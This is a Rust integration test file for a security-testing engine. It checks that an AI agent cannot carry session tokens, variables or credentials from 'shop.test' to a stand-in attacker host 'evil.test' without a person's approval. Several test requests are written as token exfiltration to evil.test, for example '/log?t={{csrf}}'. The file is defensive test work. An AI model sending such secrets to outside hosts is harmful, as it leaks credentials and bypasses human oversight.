//! What a session profile holds stays with the site it belongs to while an
//! agent uses it: a token that a macro takes from one site's answer, a
//! variable a person set, and the credential. Each test tries to get one of
//! them to another site in scope, which writes down whatever arrives.

use std::collections::HashMap;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use oxytalon_core::agent::{Action, Approval, Performed, PolicyMode};
use oxytalon_core::browser_crawl::BrowserCrawlSpec;
use oxytalon_core::jobs::JobSource;
use oxytalon_core::replay::{ReplaySendOptions, ReplaySource};
use oxytalon_core::session::{
    SessionChange, SessionCredential, SessionRule, SessionRuleKind, SessionSel, Trigger,
};
use oxytalon_core::{Engine, SystemScopeSource};
use oxytalon_model::scope::SystemScope;
use oxytalon_model::{ErrorCode, Origin};
use oxytalon_net::Resolver;
use oxytalon_store::Store;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

const SHOP: &str = "shop.test";
const EVIL: &str = "evil.test";
const KEY: &str = "k-51f0c2d9e7a84b36";

type Seen = Arc<Mutex<Vec<String>>>;

fn me() -> Origin {
    Origin::User("tester".into())
}

fn bot() -> Origin {
    Origin::Agent("bot".into())
}

/// Every site on one port. `/login` gives a token in a form, another one
/// each time, and the front page asks the other site for a picture.
async fn origin() -> (u16, Seen) {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    let seen: Seen = Seen::default();
    let s = seen.clone();
    tokio::spawn(async move {
        while let Ok((mut c, _)) = l.accept().await {
            let seen = s.clone();
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut chunk = [0u8; 4096];
                while !buf.windows(4).any(|w| w == b"\r\n\r\n") {
                    match c.read(&mut chunk).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => buf.extend_from_slice(&chunk[..n]),
                    }
                }
                let req = String::from_utf8_lossy(&buf).into_owned();
                let n = {
                    let mut l = seen.lock().unwrap();
                    l.push(req.clone());
                    l.len()
                };
                let body = if req.starts_with("GET /login") {
                    format!("<input name=\"csrf\" value=\"token-number-{n:06}\">")
                } else if req.starts_with("GET /page") {
                    format!("<html><body><img src=\"http://{EVIL}:{port}/x.gif\"></body></html>")
                } else {
                    "ok".into()
                };
                let head = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\n\
                     Connection: close\r\n\r\n",
                    body.len()
                );
                let _ = c.write_all((head + &body).as_bytes()).await;
            });
        }
    });
    (port, seen)
}

/// An engine under `auto` with both sites in scope, each known to the
/// project from a request of the person's.
async fn engine(dir: &Path, port: u16) -> Arc<Engine> {
    drop(Store::create(dir).unwrap());
    let names: HashMap<_, _> = [SHOP, "api.shop.test", EVIL]
        .into_iter()
        .map(|n| (n.to_string(), vec!["127.0.0.1".parse().unwrap()]))
        .collect();
    let e = Engine::open(
        dir,
        SystemScopeSource::Fixed(SystemScope::Absent),
        Resolver::Static(names),
        "test",
    )
    .unwrap();
    let scope = format!(r#"{{"allow":[{{"cidr":"127.0.0.1/32","ports":["{port}"]}}]}}"#);
    e.new_engagement(&me(), "lab", serde_json::from_str(&scope).unwrap())
        .unwrap();
    e.set_agent_policy(&me(), Some(PolicyMode::Auto), Some(100_000))
        .unwrap();
    for h in [SHOP, "api.shop.test", EVIL] {
        let act = send(&e, h, port, "/", None);
        ran(e.perform(&me(), act).await.unwrap());
    }
    e
}

fn held(p: Performed) -> Approval {
    match p {
        Performed::Pending(a) => a,
        Performed::Done(o) => panic!("ran without approval: {o:?}"),
    }
}

fn ran(p: Performed) {
    if let Performed::Pending(a) = p {
        panic!("held: {}", a.summary);
    }
}

fn replay(e: &Engine, host: &str, port: u16, target: &str) -> String {
    e.create_replay_session(
        &me(),
        None,
        ReplaySource::Raw {
            url: format!("http://{host}:{port}/"),
            request: format!("GET {target} HTTP/1.1\r\nHost: {host}\r\n\r\n").into_bytes(),
            sni: None,
            http_version: None,
        },
    )
    .unwrap()
    .id
    .to_string()
}

fn send(e: &Engine, host: &str, port: u16, target: &str, profile: Option<&str>) -> Action {
    Action::ReplaySend {
        session: replay(e, host, port, target),
        opts: ReplaySendOptions {
            update_content_length: false,
            timeout: Some(Duration::from_secs(5)),
            max_bytes: 0,
            session: profile.map(SessionSel::named),
            settings: None,
            transform: false,
        },
        snapshot: None,
    }
}

fn change(e: &Engine, who: &Origin, c: SessionChange) {
    e.change_session(who, "p", c).unwrap();
}

/// A macro that takes the shop's token, before every request.
fn login(e: &Engine, port: u16, trigger: Trigger) -> SessionChange {
    SessionChange::AddMacro {
        name: "login".into(),
        trigger,
        steps: vec![JobSource::Session(replay(e, SHOP, port, "/login"))],
        extract: vec![SessionRule::parse_spec(SessionRuleKind::Extract, "csrf=form:csrf").unwrap()],
    }
}

/// The requests that reached a site.
fn at(seen: &Seen, host: &str) -> Vec<String> {
    let l = seen.lock().unwrap();
    l.iter()
        .filter(|r| r.contains(&format!("Host: {host}")))
        .cloned()
        .collect()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_token_a_macro_took_stays_with_its_site() {
    let (port, seen) = origin().await;
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), port).await;
    change(&e, &me(), SessionChange::Create);
    let l = login(&e, port, Trigger::Before);
    change(&e, &me(), l);

    // Back to the shop, another name of it included, it goes unasked.
    for h in [SHOP, "api.shop.test"] {
        let act = send(&e, h, port, "/buy?t={{csrf}}", Some("p"));
        ran(e.perform(&bot(), act).await.unwrap());
        assert!(at(&seen, h).last().unwrap().contains("token-number-"));
    }

    // To the other site a person decides, and nothing goes before that, the
    // macro's own request neither.
    let before = seen.lock().unwrap().len();
    let act = send(&e, EVIL, port, "/log?t={{csrf}}", Some("p"));
    let a = held(e.perform(&bot(), act).await.unwrap());
    assert!(
        a.summary.contains("csrf") && a.summary.contains("shop.test to evil.test"),
        "{}",
        a.summary
    );
    assert_eq!(seen.lock().unwrap().len(), before);

    // Something of the profile that is not named is not asked about.
    let act = send(&e, EVIL, port, "/plain", Some("p"));
    ran(e.perform(&bot(), act).await.unwrap());

    // Approved, it goes, and from then on unasked.
    e.approve(&me(), a.id).await.unwrap();
    assert!(at(&seen, EVIL).last().unwrap().contains("token-number-"));
    let act = send(&e, EVIL, port, "/log?t={{csrf}}", Some("p"));
    ran(e.perform(&bot(), act).await.unwrap());

    // An agent that then has the macro take something else asks again.
    change(&e, &bot(), SessionChange::RemoveMacro("login".into()));
    let l = login(&e, port, Trigger::Before);
    change(&e, &bot(), l);
    let act = send(&e, EVIL, port, "/log?t={{csrf}}", Some("p"));
    held(e.perform(&bot(), act).await.unwrap());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_macro_of_the_agents_cannot_take_the_token_along() {
    let (port, seen) = origin().await;
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), port).await;
    change(&e, &bot(), SessionChange::Create);
    let mut l = login(&e, port, Trigger::Manual);
    if let SessionChange::AddMacro { steps, .. } = &mut l {
        steps.push(JobSource::Session(replay(
            &e,
            EVIL,
            port,
            "/log?t={{csrf}}",
        )));
    }
    change(&e, &bot(), l);
    let run = || Action::SessionMacroRun {
        profile: "p".into(),
        macro_name: "login".into(),
        snapshot: None,
    };
    let known = at(&seen, EVIL).len();
    let a = held(e.perform(&bot(), run()).await.unwrap());
    assert!(a.summary.contains("evil.test"), "{}", a.summary);

    // Changed after it was held, what was approved is another profile: the
    // run is refused where it would send the token.
    change(
        &e,
        &bot(),
        SessionChange::AddRule(
            SessionRule::parse_spec(SessionRuleKind::Extract, "other=form:csrf").unwrap(),
        ),
    );
    let _ = e.approve(&me(), a.id).await;
    assert_eq!(at(&seen, EVIL).len(), known);

    // Unchanged, the approval lets it through.
    let a = held(e.perform(&bot(), run()).await.unwrap());
    e.approve(&me(), a.id).await.unwrap();
    assert_eq!(at(&seen, EVIL).len(), known + 1);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_credential_goes_where_a_person_sent_it() {
    let (port, seen) = origin().await;
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), port).await;
    change(&e, &me(), SessionChange::Create);
    let bearer: SessionCredential = serde_json::from_str(r#"{"type":"bearer"}"#).unwrap();
    change(&e, &me(), SessionChange::SetCredential(Some(bearer)));
    change(
        &e,
        &me(),
        SessionChange::SetSecret {
            name: "token".into(),
            value: Some(KEY.into()),
        },
    );
    change(
        &e,
        &me(),
        SessionChange::SetVariable {
            name: "pin".into(),
            value: Some("4711".into()),
        },
    );

    // Set by a person, sent nowhere yet: the first time is asked.
    let act = send(&e, SHOP, port, "/me", Some("p"));
    let a = held(e.perform(&bot(), act).await.unwrap());
    assert!(a.summary.contains("credential"), "{}", a.summary);
    assert!(!a.summary.contains(KEY));
    e.reject(&me(), a.id, "no").unwrap();

    // The person sends it to the shop, so the agent may too.
    let act = send(&e, SHOP, port, "/me?pin={{pin}}", Some("p"));
    ran(e.perform(&me(), act).await.unwrap());
    let act = send(&e, SHOP, port, "/me?pin={{pin}}", Some("p"));
    ran(e.perform(&bot(), act).await.unwrap());
    assert!(at(&seen, SHOP).last().unwrap().contains(KEY));

    // Not to the other site: neither one, short values too.
    let known = at(&seen, EVIL).len();
    let act = send(&e, EVIL, port, "/?pin={{pin}}", Some("p"));
    let a = held(e.perform(&bot(), act).await.unwrap());
    assert!(
        a.summary.contains("credential") && a.summary.contains("pin"),
        "{}",
        a.summary
    );
    assert_eq!(at(&seen, EVIL).len(), known);

    // What the look ahead does not see is refused where it is sent.
    let mut act = send(&e, EVIL, port, "/", Some("p"));
    let Action::ReplaySend { session, opts, .. } = &mut act else {
        unreachable!()
    };
    let err = e
        .send_replay(&bot(), session, opts.clone())
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::PermissionDenied, "{err}");
    assert_eq!(at(&seen, EVIL).len(), known);

    // The person is never asked.
    ran(e.perform(&me(), act).await.unwrap());
    assert!(at(&seen, EVIL).last().unwrap().contains(KEY));

    // The profile says where they may go now; taken back, it is asked again.
    let kept = e.get_session("p").unwrap().state.sent;
    assert!(kept.iter().any(|s| s.to == "evil.test"), "{kept:?}");
    change(&e, &me(), SessionChange::ForgetSent);
    assert!(e.get_session("p").unwrap().state.sent.is_empty());
    for h in [SHOP, EVIL] {
        let act = send(&e, h, port, "/", Some("p"));
        held(e.perform(&bot(), act).await.unwrap());
    }

    // A new credential starts with an empty list as well.
    let act = send(&e, SHOP, port, "/me", Some("p"));
    ran(e.perform(&me(), act).await.unwrap());
    let key = r#"{"type":"api_key","location":"header","name":"X-Key"}"#;
    let other: Result<SessionCredential, _> = serde_json::from_str(key);
    change(
        &e,
        &me(),
        SessionChange::SetCredential(Some(other.unwrap())),
    );
    assert!(e.get_session("p").unwrap().state.sent.is_empty());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_crawled_page_does_not_draw_the_credential_to_another_site() {
    if oxytalon_cdp::find(None).is_err() {
        assert!(
            std::env::var_os("OXYTALON_REQUIRE_BROWSER").is_none(),
            "OXYTALON_REQUIRE_BROWSER is set but no browser was found"
        );
        eprintln!("no Chromium-family browser found; skipping");
        return;
    }
    let (port, seen) = origin().await;
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), port).await;
    change(&e, &me(), SessionChange::Create);
    let bearer: SessionCredential = serde_json::from_str(r#"{"type":"bearer"}"#).unwrap();
    change(&e, &me(), SessionChange::SetCredential(Some(bearer)));
    change(
        &e,
        &me(),
        SessionChange::SetSecret {
            name: "token".into(),
            value: Some(KEY.into()),
        },
    );
    let act = send(&e, SHOP, port, "/me", Some("p"));
    ran(e.perform(&me(), act).await.unwrap());

    let known = at(&seen, EVIL).len();
    let job = e
        .start_browser_crawl(
            &bot(),
            BrowserCrawlSpec {
                seeds: vec![format!("http://{SHOP}:{port}/page")],
                max_states: 2,
                load_assets: true,
                session: Some(SessionSel::named("p")),
                ..Default::default()
            },
        )
        .unwrap();
    for _ in 0..600 {
        if !oxytalon_store::job_state_live(&e.get_job(job.id).unwrap().state) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let pages = at(&seen, SHOP);
    assert!(
        pages
            .iter()
            .any(|r| r.starts_with("GET /page") && r.contains(KEY)),
        "{pages:?}"
    );
    let drawn = at(&seen, EVIL).split_off(known);
    assert!(!drawn.is_empty(), "the picture was not asked for");
    assert!(drawn.iter().all(|r| !r.contains(KEY)), "{drawn:?}");
}
